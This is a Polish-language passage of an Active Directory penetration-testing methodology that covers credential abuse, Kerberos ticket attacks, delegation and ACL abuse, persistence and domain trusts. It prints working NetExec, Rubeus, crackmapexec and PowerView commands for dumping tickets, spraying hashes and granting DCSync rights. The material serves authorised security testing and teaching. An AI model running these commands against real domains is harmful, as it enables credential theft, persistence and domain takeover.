Konta komputerów przygotowane do dołączania starszych systemów mogą zachować przewidywalne hasło początkowe. Moduł `pre2k` narzędzia NetExec identyfikuje charakterystyczną wartość `userAccountControl` równą `4128` (`WORKSTATION_TRUST_ACCOUNT | PASSWD_NOTREQD`) i próbuje uzyskać bilet Kerberos TGT, używając pierwszych 14 znaków nazwy komputera zapisanej małymi literami, bez końcowego `$`. Traktuj tę wartość UAC jako kryterium wyboru kandydatów, zamiast zakładać, że samo członkostwo w grupie **Pre-Windows 2000 Compatible Access** dowodzi słabości hasła.<sup>[[18]](#references)[[20]](#references)</sup>

Użyj uwierzytelnionej enumeracji LDAP, aby przetestować kandydatów i zapisać uzyskane bilety TGT. `ALL=True` rozszerza testowanie na obiekty spoza domyślnego filtra `4128`.<sup>[[18]](#references)</sup>

```bash
netexec ldap dc.corp.local -u auditor -p 'Password!' -M pre2k
netexec ldap dc.corp.local -u auditor -p 'Password!' -M pre2k -o ALL=True

# Validate a candidate explicitly with Kerberos
netexec ldap dc.corp.local -u 'APP01$' -p app01 -k
```

Niepowodzenie domyślnego powiązania/uwierzytelniania NTLM **nie** unieważnia tego ustalenia: przetestuj opcję `-k`, nazwę FQDN wskazującą na kontroler domeny oraz zegar zsynchronizowany z KDC. Pomyślne uruchomienia modułu zapisują listy kandydatów i uzyskane pliki ccache w katalogu `~/.nxc/modules/pre2k/`.<sup>[[18]](#references)[[20]](#references)</sup>

Po przejęciu podmiotu komputera sprawdź jego zagnieżdżone członkostwa w grupach i uprawnienia do działań wychodzących. W szczególności podmioty wymienione w deskryptorze zabezpieczeń atrybutu `msDS-GroupMSAMembership` konta gMSA mogą odczytać `msDS-ManagedPassword`; dane wyjściowe `--gmsa` narzędzia NetExec pokazują dozwolone podmioty i zwracają bieżący skrót NT, jeśli uwierzytelniający się komputer ma odpowiednie uprawnienia.<sup>[[19]](#references)[[20]](#references)</sup>

```bash
# Enumerate gMSAs and their password readers with the initial user
netexec ldap dc.corp.local -u auditor -p 'Password!' --gmsa

# Re-query as the compromised computer through Kerberos
netexec ldap dc.corp.local -u 'APP01$' -p app01 -k --gmsa
```

Następnie oceń odzyskane konto gMSA tak jak każde inne poświadczenie: sprawdź członkostwo w grupach lokalnych i domenowych, uprawnienia logowania, SPN-y, delegowanie i dostępne usługi, zanim spróbujesz pass-the-hash. Ta metoda pobierania oparta na listach ACL różni się od [Golden gMSA/dMSA](golden-dmsa-gmsa.md), które wyprowadza zarządzane hasła po przejęciu klucza głównego KDS.<sup>[[20]](#references)</sup>

Podmiot komputera może też mieć uprawnienia do zarządzania innymi obiektami komputerów lub grupami. Po uzyskaniu takiego podmiotu sprawdź osobno jego zagnieżdżone członkostwa i efektywne listy ACL: prawo zapisu do innego obiektu komputera może umożliwić zmianę konta, a uprawnienia związane z członkostwem w grupie mogą prowadzić do uzyskania roli logowania. Sama flaga konta etapowego, przewidywalna konwencja nazewnictwa lub relacja `GenericWrite` nie dowodzą pełnej ścieżki.

Czytelna kopia obiektu typu blob `msDS-ManagedPassword` w pliku, udziale lub kopii zapasowej stanowi odrębną ścieżkę narażenia: lista ACL ograniczająca odczyt LDAP nie chroni kopii przechowywanej w innym miejscu. Przed interpretacją sprawdź, czy dane są obiektem typu blob z hasłem zarządzanym, i odróżnij tę sytuację zarówno od autoryzowanego odczytu LDAP, jak i wyprowadzania klucza głównego KDS.

### <span class="translation-source-anchor" id="kerberoast"></span>Kerberoasting

Kerberoasting polega na pozyskiwaniu **biletów TGS** używanych przez usługi powiązane z kontami użytkowników i łamaniu ich szyfrowania — opartego na hasłach użytkowników — **offline**.

Więcej na ten temat:


{{#ref}}
kerberoast.md
{{#endref}}

### <span class="translation-source-anchor" id="remote-connection-rdp-ssh-ftp-win-rm-etc"></span>Połączenie zdalne (RDP, SSH, FTP, Win-RM itp.)

Po uzyskaniu danych uwierzytelniających możesz sprawdzić, czy masz dostęp do jakiejś **maszyny**. Możesz w tym celu użyć **CrackMapExec** , aby spróbować połączyć się z różnymi serwerami za pomocą różnych protokołów, zgodnie z wynikami skanowania portów.

### <span class="translation-source-anchor" id="local-privilege-escalation"></span>Lokalna eskalacja uprawnień

Jeśli udało Ci się przejąć dane uwierzytelniające lub sesję zwykłego użytkownika domeny i masz dostęp do **dowolnej maszyny w domenie**, poszukaj sposobu na **lokalne podniesienie uprawnień i pozyskanie danych uwierzytelniających**. Uprawnienia administratora lokalnego mogą pozwolić Ci na **zrzucenie skrótów haseł innych użytkowników** z pamięci (LSASS) i pamięci lokalnej (SAM).

W tej książce znajduje się osobna strona poświęcona [**lokalnemu podnoszeniu uprawnień w systemie Windows**](../windows-local-privilege-escalation/index.html) oraz [**lista kontrolna**](../checklist-windows-privilege-escalation.md). Nie zapomnij też użyć [**WinPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite).

### <span class="translation-source-anchor" id="current-session-tickets"></span>Bilety bieżącej sesji

Jest **mało prawdopodobne** , że znajdziesz **bilety** bieżącego użytkownika, które **zapewnią Ci dostęp** do nieoczekiwanych zasobów, ale możesz to sprawdzić:

```bash
## List all tickets (if not admin, only current user tickets)
.\Rubeus.exe triage
## Dump the interesting one by luid
.\Rubeus.exe dump /service:krbtgt /luid:<luid> /nowrap
[IO.File]::WriteAllBytes("ticket.kirbi", [Convert]::FromBase64String("<BASE64_TICKET>"))
```

### <span class="translation-source-anchor" id="ntlm-relay-1"></span>Przekaźnik NTLM

Mając poświadczenia domenowe lub sesję użytkownika, wróć do tematu [**ataków przekaźnikowych**](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#relay-attack) NTLM: uwierzytelnione techniki enumeracji i wymuszania uwierzytelnienia mogą ujawnić ścieżki ataku przekaźnikowego, które były niedostępne podczas rozpoznania bez uwierzytelnienia.

### <span class="translation-source-anchor" id="looks-for-creds-in-computer-shares--smb-shares"></span>Wyszukiwanie poświadczeń w udziałach komputerów | Udziały SMB

Mając już podstawowe dane uwierzytelniające, sprawdź, czy możesz **znaleźć** jakieś **interesujące pliki udostępniane w domenie AD**. Możesz zrobić to ręcznie, ale jest to bardzo żmudne i powtarzalne zadanie (zwłaszcza gdy znajdziesz setki dokumentów do sprawdzenia).

[**Skorzystaj z tego odnośnika, aby poznać narzędzia, których możesz użyć.**](../../network-services-pentesting/pentesting-smb/index.html#domain-shared-folders-search)

### <span class="translation-source-anchor" id="steal-ntlm-creds-1"></span>Kradzież poświadczeń NTLM

Jeśli możesz **uzyskać dostęp do innych komputerów lub udziałów** , możesz **umieścić pliki** (np. plik SCF), które po otwarciu **wywołają uwierzytelnianie NTLM wobec Ciebie** , dzięki czemu możesz **ukraść** **wyzwanie NTLM** i je złamać:


{{#ref}}
../ntlm/places-to-steal-ntlm-creds.md
{{#endref}}

### <span class="translation-source-anchor" id="cve-2021-1675cve-2021-34527-printnightmare"></span>CVE-2021-1675/CVE-2021-34527 Koszmar drukowania

Ta podatność pozwalała każdemu uwierzytelnionemu użytkownikowi **przejąć kontroler domeny**.


{{#ref}}
printnightmare.md
{{#endref}}

## <span class="translation-source-anchor" id="privilege-escalation-on-active-directory-with-privileged-credentialssession"></span>Eskalacja uprawnień w Active Directory Z użyciem uprzywilejowanych poświadczeń/sesji

**Do przeprowadzenia poniższych ataków zwykłe konto użytkownika domeny nie wystarczy — potrzebujesz specjalnych uprawnień/poświadczeń.**

### <span class="translation-source-anchor" id="hash-extraction"></span>Wyodrębnianie skrótów

Miejmy nadzieję, że udało Ci się **przejąć konto lokalnego administratora** za pomocą [AsRepRoast](asreproast.md), [rozpylania haseł](password-spraying.md), [Kerberoast](kerberoast.md), [Respondera](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md), w tym przekazywania uwierzytelniania, [EvilSSDP](../../network-services-pentesting/1900-udp-ssdp-upnp-spoofing.md), [lokalnie eskalując uprawnienia](../windows-local-privilege-escalation/index.html).\
Następnie pora zrzucić wszystkie skróty z pamięci i lokalnego komputera.\
[**Przeczytaj tę stronę, aby poznać różne sposoby uzyskiwania skrótów.**](https://github.com/carlospolop/hacktricks/blob/master/windows-hardening/active-directory-methodology/broken-reference/README.md)

### <span class="translation-source-anchor" id="pass-the-hash"></span>Przekazywanie skrótu

**Gdy masz już skrót użytkownika**, możesz go użyć, aby się pod niego **podszyć** .\
Musisz użyć **narzędzia** , które **przeprowadzi** **uwierzytelnianie NTLM z użyciem** tego **skrótu**, **albo** możesz utworzyć nowy **sessionlogon** i **wstrzyknąć** ten **skrót** do **LSASS**, aby podczas każdego **uwierzytelniania NTLM** używany był ten **skrót.** To ostatnie rozwiązanie stosuje mimikatz.\
[**Przeczytaj tę stronę, aby uzyskać więcej informacji.**](../ntlm/index.html#pass-the-hash)

### <span class="translation-source-anchor" id="over-pass-the-hashpass-the-key"></span>O Pass the Hash/Pass the Key

Celem tego ataku jest **użycie skrótu NTLM użytkownika do żądania biletów Kerberos**, jako alternatywy dla powszechnie stosowanego Pass The Hash w protokole NTLM. Może to być szczególnie **przydatne w sieciach, w których protokół NTLM jest wyłączony** i do uwierzytelniania dozwolony jest wyłącznie **Kerberos** .


{{#ref}}
over-pass-the-hash-pass-the-key.md
{{#endref}}

### <span class="translation-source-anchor" id="pass-the-ticket"></span>Przekaż bilet

W metodzie ataku **Pass The Ticket (PTT)** atakujący **kradną bilet uwierzytelniający użytkownika** , zamiast jego hasła lub skrótów. Następnie używają skradzionego biletu, aby **podszyć się pod użytkownika** i uzyskać nieautoryzowany dostęp do zasobów i usług w sieci.


{{#ref}}
pass-the-ticket.md
{{#endref}}

### <span class="translation-source-anchor" id="credentials-reuse"></span>Ponowne użycie poświadczeń

Jeśli znasz **skrót** lub **hasło** **lokalnego administratora**, spróbuj **zalogować się lokalnie** na innych **komputerach** przy użyciu tych danych.

```bash
# Local Auth Spray (once you found some local admin pass or hash)
## --local-auth flag indicate to only try 1 time per machine
crackmapexec smb --local-auth 10.10.10.10/23 -u administrator -H 10298e182387f9cab376ecd08491764a0 | grep +
```

> [!WARNING]
> Pamiętaj, że jest to dość **hałaśliwe** , a **LAPS** może temu **zaradzić** .

### <span class="translation-source-anchor" id="mssql-abuse--trusted-links"></span>Nadużycia MSSQL i zaufane łącza

Jeśli użytkownik ma uprawnienia do **dostępu do instancji MSSQL**, może użyć ich do **wykonywania poleceń** na hoście MSSQL (jeśli działa jako SA), **wykradania** **skrótu** NetNTLM, a nawet przeprowadzenia **ataku** **przekaźnikowego**.\
Jeśli instancja MSSQL jest zaufana przez inną instancję za pośrednictwem łącza do bazy danych, użytkownik z uprawnieniami do połączonej bazy może **wykorzystać relację zaufania do wykonywania zapytań w drugiej instancji**. Te relacje zaufania można łączyć, aż w końcu dotrą do błędnie skonfigurowanej bazy danych, w której użytkownik będzie mógł wykonywać polecenia.\
**Połączenia między bazami danych działają również w przypadku relacji zaufania między lasami.**


{{#ref}}
abusing-ad-mssql.md
{{#endref}}

### <span class="translation-source-anchor" id="it-assetdeployment-platforms-abuse"></span>Nadużywanie platform do zarządzania zasobami IT i wdrażania oprogramowania

Pakiety innych firm do inwentaryzacji i wdrażania oprogramowania często udostępniają skuteczne metody uzyskiwania poświadczeń i wykonywania kodu. Zobacz:

{{#ref}}
sccm-management-point-relay-sql-policy-secrets.md
{{#endref}}

{{#ref}}
lansweeper-security.md
{{#endref}}

### <span class="translation-source-anchor" id="unconstrained-delegation"></span>Delegowanie bez ograniczeń

Jeśli znajdziesz dowolny obiekt komputera z atrybutem [ADS_UF_TRUSTED_FOR_DELEGATION](<https://msdn.microsoft.com/en-us/library/aa772300(v=vs.85).aspx>) i masz uprawnienia domenowe na tym komputerze, będziesz mieć możliwość wyodrębnienia z pamięci biletów TGT wszystkich użytkowników logujących się na tym komputerze.\
Jeśli więc **administrator domeny zaloguje się na tym komputerze**, będziesz mieć możliwość wyodrębnienia jego biletu TGT i podszycia się pod niego przy użyciu [Pass the Ticket](pass-the-ticket.md).\
Dzięki delegowaniu z ograniczeniami można nawet **automatycznie przejąć serwer wydruku** (miejmy nadzieję, że będzie to kontroler domeny).


{{#ref}}
unconstrained-delegation.md
{{#endref}}

### <span class="translation-source-anchor" id="constrained-delegation"></span>Delegowanie z ograniczeniami

Jeśli użytkownik lub komputer ma uprawnienia do „delegowania z ograniczeniami”, będzie mógł **podszywać się pod dowolnego użytkownika, aby uzyskać dostęp do określonych usług na komputerze**.\
Jeśli następnie **przejmiesz skrót** tego użytkownika lub komputera, będziesz móc **podszyć się pod dowolnego użytkownika** (nawet administratora domeny), aby uzyskać dostęp do określonych usług.


{{#ref}}
constrained-delegation.md
{{#endref}}

### <span class="translation-source-anchor" id="resourced-based-constrain-delegation"></span>Delegowanie z ograniczeniami oparte na zasobach

Uprawnienie **WRITE** do obiektu usługi Active Directory na komputerze zdalnym umożliwia uzyskanie możliwości wykonywania kodu z **podwyższonymi uprawnieniami**:


{{#ref}}
resource-based-constrained-delegation.md
{{#endref}}

### <span class="translation-source-anchor" id="permissionsacls-abuse"></span>Nadużywanie uprawnień/list kontroli dostępu (ACL)

Przejęty użytkownik może mieć **interesujące uprawnienia do niektórych obiektów domeny** , które mogą umożliwić **przemieszczanie się** w sieci/**eskalację** uprawnień.


{{#ref}}
acl-persistence-abuse/
{{#endref}}

### <span class="translation-source-anchor" id="printer-spooler-service-abuse"></span>Nadużywanie usługi buforowania wydruku

Wykrytą w domenie **nasłuchującą usługę buforowania wydruku** można **wykorzystać** do **pozyskania nowych poświadczeń** i **eskalacji uprawnień**.


{{#ref}}
printers-spooler-service-abuse.md
{{#endref}}

### <span class="translation-source-anchor" id="third-party-sessions-abuse"></span>Nadużywanie sesji innych użytkowników

Jeśli **inni użytkownicy** **uzyskają dostęp** do **przejętego** komputera, można **pozyskać poświadczenia z pamięci** , a nawet **wstrzyknąć sygnały beacon do ich procesów** , aby się pod nich podszyć.\
Użytkownicy zazwyczaj uzyskują dostęp do systemu przez RDP, dlatego poniżej opisano kilka ataków na sesje RDP innych użytkowników:


{{#ref}}
rdp-sessions-abuse.md
{{#endref}}

### LAPS

**LAPS** zapewnia system zarządzania **hasłem lokalnego administratora** na komputerach przyłączonych do domeny, dzięki czemu jest ono **losowe**, unikatowe i często **zmieniane**. Hasła te są przechowywane w usłudze Active Directory, a dostęp do nich jest kontrolowany za pomocą list kontroli dostępu (ACL), tak aby miały go wyłącznie upoważnieni użytkownicy. Mając wystarczające uprawnienia do dostępu do tych haseł, można przejść do innych komputerów.


{{#ref}}
laps.md
{{#endref}}

### <span class="translation-source-anchor" id="certificate-theft"></span>Kradzież certyfikatów

Informacje o rejestrowaniu certyfikatów w AD CS, mapowaniu certyfikatów i ich enumeracji przed podjęciem próby kradzieży certyfikatów lub nadużycia szablonów znajdziesz w [omówieniu certyfikatów AD](ad-certificates.md).

**Pozyskanie certyfikatów** z przejętej maszyny może być sposobem na eskalację uprawnień w środowisku:


{{#ref}}
ad-certificates/certificate-theft.md
{{#endref}}

### <span class="translation-source-anchor" id="certificate-templates-abuse"></span>Nadużywanie szablonów certyfikatów

Jeśli skonfigurowano **podatne szablony** , można je wykorzystać do eskalacji uprawnień:


{{#ref}}
ad-certificates/domain-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="post-exploitation-with-high-privilege-account"></span>Działania po eksploatacji przy użyciu konta z wysokimi uprawnieniami

### <span class="translation-source-anchor" id="dumping-domain-credentials"></span>Zrzucanie poświadczeń domenowych

Gdy uzyskasz uprawnienia **administratora domeny** lub, co jeszcze lepsze, **administratora przedsiębiorstwa** , możesz **zrzucić** **bazę danych domeny**: _ntds.dit_.

[**Więcej informacji o ataku DCSync znajdziesz tutaj**](dcsync.md).

[**Więcej informacji o kradzieży pliku NTDS.dit znajdziesz tutaj**](https://github.com/carlospolop/hacktricks/blob/master/windows-hardening/active-directory-methodology/broken-reference/README.md)

Czytelne archiwum kopii zapasowej zawierające `ntds.dit` wraz z gałęzią rejestru `SYSTEM` należy traktować jako ujawnione dane katalogowe jeszcze przed rozpakowaniem. Nieaktualny skrót hasła nie oznacza, że inne atrybuty obiektu są bezpieczne: pola takie jak `description` mogą zawierać poświadczenia lub notatki operacyjne. Najpierw sprawdź nazwy elementów archiwum i nie umieszczaj rozpakowanej zawartości bazy danych w standardowych wynikach enumeracji.

### <span class="translation-source-anchor" id="privesc-as-persistence"></span>Eskalacja uprawnień jako mechanizm utrzymania dostępu

Niektóre z omówionych wcześniej technik można wykorzystać do utrzymania dostępu.\
Na przykład można:

- Uczynić użytkowników podatnymi na atak [**Kerberoast**](kerberoast.md)

  ```bash
  Set-DomainObject -Identity <username> -Set @{serviceprincipalname="fake/NOTHING"}r
  ```

- Uczynić użytkowników podatnymi na atak [**ASREPRoast**](asreproast.md)

  ```bash
  Set-DomainObject -Identity <username> -XOR @{UserAccountControl=4194304}
  ```

- Przyznać użytkownikowi uprawnienia [**DCSync**](#dcsync)

  ```bash
  Add-DomainObjectAcl -TargetIdentity "DC=SUB,DC=DOMAIN,DC=LOCAL" -PrincipalIdentity bfarmer -Rights DCSync
  ```

### <span class="translation-source-anchor" id="silver-ticket"></span>Srebrny bilet

**Atak Silver Ticket** polega na utworzeniu **prawidłowego biletu usługi Ticket Granting Service (TGS)** dla określonej usługi przy użyciu **skrótu NTLM** (na przykład **skrótu konta komputera**). Ta metoda służy do **uzyskania dostępu do uprawnień usługi**.


{{#ref}}
silver-ticket.md
{{#endref}}

### <span class="translation-source-anchor" id="golden-ticket"></span>Złoty bilet

**Atak Golden Ticket** polega na uzyskaniu przez atakującego dostępu do **skrótu NTLM konta krbtgt** w środowisku Active Directory (AD). To konto jest szczególne, ponieważ służy do podpisywania wszystkich **biletów Ticket Granting Ticket (TGT)**, które są niezbędne do uwierzytelniania w sieci AD.

Gdy atakujący zdobędzie ten skrót, może utworzyć **TGT** dla dowolnie wybranego konta (atak Silver Ticket).


{{#ref}}
golden-ticket.md
{{#endref}}

### <span class="translation-source-anchor" id="diamond-ticket"></span>Bilet diamentowy

Przypominają złote bilety, ale są fałszowane w sposób, który **pozwala ominąć typowe mechanizmy wykrywania złotych biletów.**


{{#ref}}
diamond-ticket.md
{{#endref}}

### <span class="translation-source-anchor" id="certificates-account-persistence"></span>**Utrzymywanie dostępu do konta za pomocą certyfikatów**

**Posiadanie certyfikatów konta lub możliwość ich uzyskania** to bardzo dobry sposób na utrzymanie dostępu do konta użytkownika (nawet jeśli zmieni hasło):


{{#ref}}
ad-certificates/account-persistence.md
{{#endref}}

### <span class="translation-source-anchor" id="certificates-domain-persistence"></span>**Utrzymywanie dostępu do domeny za pomocą certyfikatów**

**Certyfikatów można również użyć do utrzymania wysokich uprawnień w domenie:**


{{#ref}}
ad-certificates/domain-persistence.md
{{#endref}}

### <span class="translation-source-anchor" id="adminsdholder-group"></span>Grupa AdminSDHolder

Obiekt **AdminSDHolder** w usłudze Active Directory zapewnia bezpieczeństwo **grup uprzywilejowanych** (takich jak Domain Admins i Enterprise Admins), stosując standardową **listę kontroli dostępu (ACL)** do tych grup, aby zapobiec nieautoryzowanym zmianom. Można jednak wykorzystać tę funkcję: jeśli atakujący zmodyfikuje listę ACL obiektu AdminSDHolder, przyznając zwykłemu użytkownikowi pełny dostęp, użytkownik ten uzyska szeroką kontrolę nad wszystkimi grupami uprzywilejowanymi. Ten środek bezpieczeństwa, mający zapewniać ochronę, może więc przynieść odwrotny skutek i umożliwić nieuprawniony dostęp, jeśli nie będzie ściśle monitorowany.

[**Więcej informacji o grupie AdminDSHolder znajdziesz tutaj.**](privileged-groups-and-token-privileges.md#adminsdholder-group)

### <span class="translation-source-anchor" id="dsrm-credentials"></span>Poświadczenia DSRM

Na każdym **kontrolerze domeny (DC)** znajduje się konto **lokalnego administratora** . Po uzyskaniu uprawnień administratora na takim komputerze można wyodrębnić skrót lokalnego konta Administratora za pomocą narzędzia **mimikatz**. Następnie konieczna jest modyfikacja rejestru, aby **włączyć używanie tego hasła**, co umożliwi zdalny dostęp do lokalnego konta Administratora.


{{#ref}}
dsrm-credentials.md
{{#endref}}

### <span class="translation-source-anchor" id="acl-persistence"></span>Utrzymywanie dostępu za pomocą list ACL

Można **przyznać** **specjalne uprawnienia** **użytkownikowi** do określonych obiektów domeny, co pozwoli mu **w przyszłości eskalować uprawnienia**.


{{#ref}}
acl-persistence-abuse/
{{#endref}}

### <span class="translation-source-anchor" id="security-descriptors"></span>Deskryptory zabezpieczeń

**Deskryptory zabezpieczeń** służą do **przechowywania** **uprawnień** , jakie **obiekt** ma **względem** innego **obiektu**. Niewielka **zmiana** **w** **deskryptorze zabezpieczeń** obiektu może zapewnić bardzo interesujące uprawnienia do tego obiektu, bez konieczności przynależności do grupy uprzywilejowanej.


{{#ref}}
security-descriptors.md
{{#endref}}

### <span class="translation-source-anchor" id="dynamic-objects-anti-forensics--evasion"></span>Obiekty dynamiczne: przeciwdziałanie analizie śledczej / unikanie wykrycia

Wykorzystaj pomocniczą klasę `dynamicObject`, aby tworzyć krótkotrwałe podmioty zabezpieczeń, obiekty GPO i rekordy DNS z atrybutami `entryTTL`/`msDS-Entry-Time-To-Die`; usuwają się automatycznie bez pozostawiania obiektów tombstone, zacierając ślady w LDAP, ale pozostawiając osierocone identyfikatory SID, nieprawidłowe odwołania `gPLink` lub buforowane odpowiedzi DNS (np. zanieczyszczenie ACE w AdminSDHolder albo złośliwe przekierowania `gPCFileSysPath`/DNS zintegrowanego z AD).

{{#ref}}
ad-dynamic-objects-anti-forensics.md
{{#endref}}

### <span class="translation-source-anchor" id="skeleton-key"></span>Klucz szkieletowy

Zmodyfikuj **LSASS** w pamięci, aby ustanowić **uniwersalne hasło**, zapewniające dostęp do wszystkich kont w domenie.


{{#ref}}
skeleton-key.md
{{#endref}}

### <span class="translation-source-anchor" id="custom-ssp"></span>Niestandardowy SSP

[Dowiedz się tutaj, czym jest SSP (Security Support Provider).](../authentication-credentials-uac-and-efs/index.html#security-support-provider-interface-sspi)\
Możesz utworzyć **własny SSP** , aby **przechwytywać** w **postaci jawnego tekstu** **dane logowania** używane do uzyskiwania dostępu do komputera.


{{#ref}}
custom-ssp.md
{{#endref}}

### DCShadow

Rejestruje **nowy kontroler domeny** w AD i używa go do **wysyłania atrybutów** (SIDHistory, SPN-y...) określonych obiektów, **nie** pozostawiając żadnych **dzienników** dotyczących **modyfikacji**. Potrzebujesz uprawnień **DA** i musisz znajdować się w **domenie głównej**.\
Pamiętaj, że użycie nieprawidłowych danych spowoduje pojawienie się dość nieprzyjemnych wpisów w dziennikach.


{{#ref}}
dcshadow.md
{{#endref}}

### <span class="translation-source-anchor" id="laps-persistence"></span>Utrzymywanie dostępu za pomocą LAPS

Wcześniej omawialiśmy, jak eskalować uprawnienia, jeśli masz **wystarczające uprawnienia do odczytu haseł LAPS**. Można jednak użyć tych haseł również do **utrzymania trwałego dostępu**.\
Sprawdź:


{{#ref}}
laps.md
{{#endref}}

## <span class="translation-source-anchor" id="forest-privilege-escalation---domain-trusts"></span>Eskalacja uprawnień w lesie — relacje zaufania domen

Firma Microsoft traktuje **las** jako granicę bezpieczeństwa. Oznacza to, że **przejęcie jednej domeny może potencjalnie doprowadzić do przejęcia całego lasu**.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="basic-information"></span>Podstawowe informacje

[**Relacja zaufania między domenami**](<http://technet.microsoft.com/en-us/library/cc759554(v=ws.10).aspx>) to mechanizm bezpieczeństwa, który umożliwia użytkownikowi z jednej **domeny** dostęp do zasobów w innej **domenie**. Tworzy ona powiązanie między systemami uwierzytelniania obu domen, dzięki czemu weryfikacja uwierzytelniania może przebiegać płynnie. Podczas konfigurowania relacji zaufania domeny wymieniają i przechowują określone **klucze** na swoich **kontrolerach domeny (DC)**, które mają kluczowe znaczenie dla integralności tej relacji.

W typowym scenariuszu, gdy użytkownik chce uzyskać dostęp do usługi w **zaufanej domenie**, musi najpierw zażądać od kontrolera domeny swojej domeny specjalnego biletu, zwanego **międzyobszarowym biletem TGT** . Ten TGT jest szyfrowany za pomocą wspólnego **klucza** , na który zgodziły się obie domeny. Następnie użytkownik przedstawia ten TGT **kontrolerowi zaufanej domeny** , aby uzyskać bilet dostępu do usługi (**TGS**). Po pomyślnej weryfikacji międzyobszarowego TGT przez kontroler zaufanej domeny wystawia on TGS, przyznając użytkownikowi dostęp do usługi.

**Kroki**:

1. **Komputer kliencki** w **Domenie 1** rozpoczyna proces, używając swojego **skrótu NTLM** , aby zażądać **biletu przyznającego bilety (TGT)** od swojego **kontrolera domeny (DC1)**.
2. Jeśli uwierzytelnienie klienta powiedzie się, DC1 wystawia nowy TGT.
3. Klient prosi następnie kontroler DC1 o **międzyobszarowy bilet TGT** , potrzebny do uzyskania dostępu do zasobów w **Domain 2**.
4. Międzyobszarowy bilet TGT jest szyfrowany za pomocą **klucza zaufania** współdzielonego przez kontrolery DC1 i DC2 w ramach dwukierunkowej relacji zaufania między domenami.
5. Klient przekazuje międzyobszarowy bilet TGT do **kontrolera domeny (DC2) w Domain 2**.
6. Kontroler DC2 weryfikuje międzyobszarowy bilet TGT za pomocą współdzielonego klucza zaufania i, jeśli jest on prawidłowy, wystawia **bilet usługi (TGS)** dla serwera w Domain 2, do którego klient chce uzyskać dostęp.
7. Na koniec klient przedstawia ten bilet TGS serwerowi. Bilet jest szyfrowany skrótem konta serwera i umożliwia dostęp do usługi w Domain 2.

### <span class="translation-source-anchor" id="different-trusts"></span>Różne typy relacji zaufania

Warto zauważyć, że **relacja zaufania może być jednokierunkowa lub dwukierunkowa**. W przypadku relacji dwukierunkowej obie domeny ufają sobie nawzajem, natomiast w relacji **jednokierunkowej** jedna domena jest **obdarzona zaufaniem** , a druga **ufająca** . W tym drugim przypadku **można uzyskać dostęp do zasobów w domenie ufającej tylko z domeny obdarzonej zaufaniem**.

Jeśli Domain A ufa Domain B, to A jest domeną ufającą, a B domeną obdarzoną zaufaniem. Ponadto w **Domain A** będzie to **wychodząca relacja zaufania**, a w **Domain B** — **przychodząca relacja zaufania**.

**Różne relacje zaufania**

- **Relacje zaufania rodzic–potomek**: To typowa konfiguracja w obrębie tego samego lasu, w której domena podrzędna automatycznie nawiązuje dwukierunkową, przechodnią relację zaufania z domeną nadrzędną. Oznacza to, że żądania uwierzytelniania mogą swobodnie przepływać między domeną nadrzędną a podrzędną.
- **Relacje zaufania między domenami podrzędnymi**: Nazywane „relacjami skrótowymi”, ustanawia się je między domenami podrzędnymi, aby przyspieszyć proces przekazywania odwołań. W złożonych lasach odwołania uwierzytelniające zazwyczaj muszą przejść w górę do korzenia lasu, a następnie w dół do domeny docelowej. Utworzenie takich połączeń skraca tę drogę, co jest szczególnie korzystne w środowiskach rozproszonych geograficznie.
- **Zewnętrzne relacje zaufania**: Ustanawia się je między różnymi, niepowiązanymi domenami; z założenia nie są przechodnie. Zgodnie z [dokumentacją firmy Microsoft](<https://technet.microsoft.com/en-us/library/cc773178(v=ws.10).aspx>), zewnętrzne relacje zaufania są przydatne do uzyskiwania dostępu do zasobów w domenie spoza bieżącego lasu, która nie jest połączona z nim relacją zaufania między lasami. Filtrowanie identyfikatorów SID zwiększa bezpieczeństwo zewnętrznych relacji zaufania.
- **Relacje zaufania między korzeniami drzew**: Są one automatycznie ustanawiane między domeną będącą korzeniem lasu a nowo dodanym korzeniem drzewa. Choć nie spotyka się ich często, relacje zaufania między korzeniami drzew są ważne przy dodawaniu nowych drzew domen do lasu. Pozwalają im zachować unikatową nazwę domeny i zapewniają przechodniość w obu kierunkach. Więcej informacji można znaleźć w [przewodniku firmy Microsoft](<https://technet.microsoft.com/en-us/library/cc773178(v=ws.10).aspx>).
- **Relacje zaufania między lasami**: Jest to dwukierunkowa, przechodnia relacja zaufania między domenami będącymi korzeniami dwóch lasów; obejmuje również filtrowanie identyfikatorów SID w celu zwiększenia bezpieczeństwa.
- **Relacje zaufania MIT**: Ustanawia się je z domenami Kerberos spoza systemu Windows, zgodnymi ze standardem [RFC4120](https://tools.ietf.org/html/rfc4120). Relacje zaufania MIT są bardziej wyspecjalizowane i przeznaczone dla środowisk wymagających integracji z systemami opartymi na Kerberosie poza ekosystemem Windows.

#### <span class="translation-source-anchor" id="other-differences-in-trusting-relationships"></span>Inne różnice w **relacjach zaufania**

- Relacja zaufania może być również **przechodnia** (A ufa B, B ufa C, więc A ufa C) lub **nieprzechodnia**.
- Relację zaufania można skonfigurować jako **zaufanie dwukierunkowe** (obie strony ufają sobie nawzajem) lub jako **zaufanie jednokierunkowe** (tylko jedna strona ufa drugiej).

### <span class="translation-source-anchor" id="attack-path"></span>Ścieżka ataku

1. **Wylicz** relacje zaufania
2. Sprawdź, czy którykolwiek **podmiot zabezpieczeń** (użytkownik/grupa/komputer) ma **dostęp** do zasobów **innej domeny**, na przykład za pośrednictwem wpisów ACE lub członkostwa w grupach tej domeny. Poszukaj **relacji między domenami** (prawdopodobnie właśnie w tym celu utworzono relację zaufania).
   1. W tym przypadku kerberoasting może być inną opcją.
3. **Przejmij** **konta** , które umożliwiają **przejście** między domenami.

Atakujący mogą uzyskać dostęp do zasobów w innej domenie za pomocą trzech podstawowych mechanizmów:

- **Członkostwo w grupach lokalnych**: Podmioty mogą zostać dodane do grup lokalnych na komputerach, takich jak grupa „Administratorzy” na serwerze, co zapewnia im znaczną kontrolę nad tym komputerem.
- **Członkostwo w grupach domeny zewnętrznej**: Podmioty mogą być również członkami grup w domenie zewnętrznej. Skuteczność tej metody zależy jednak od rodzaju relacji zaufania i zakresu grupy.
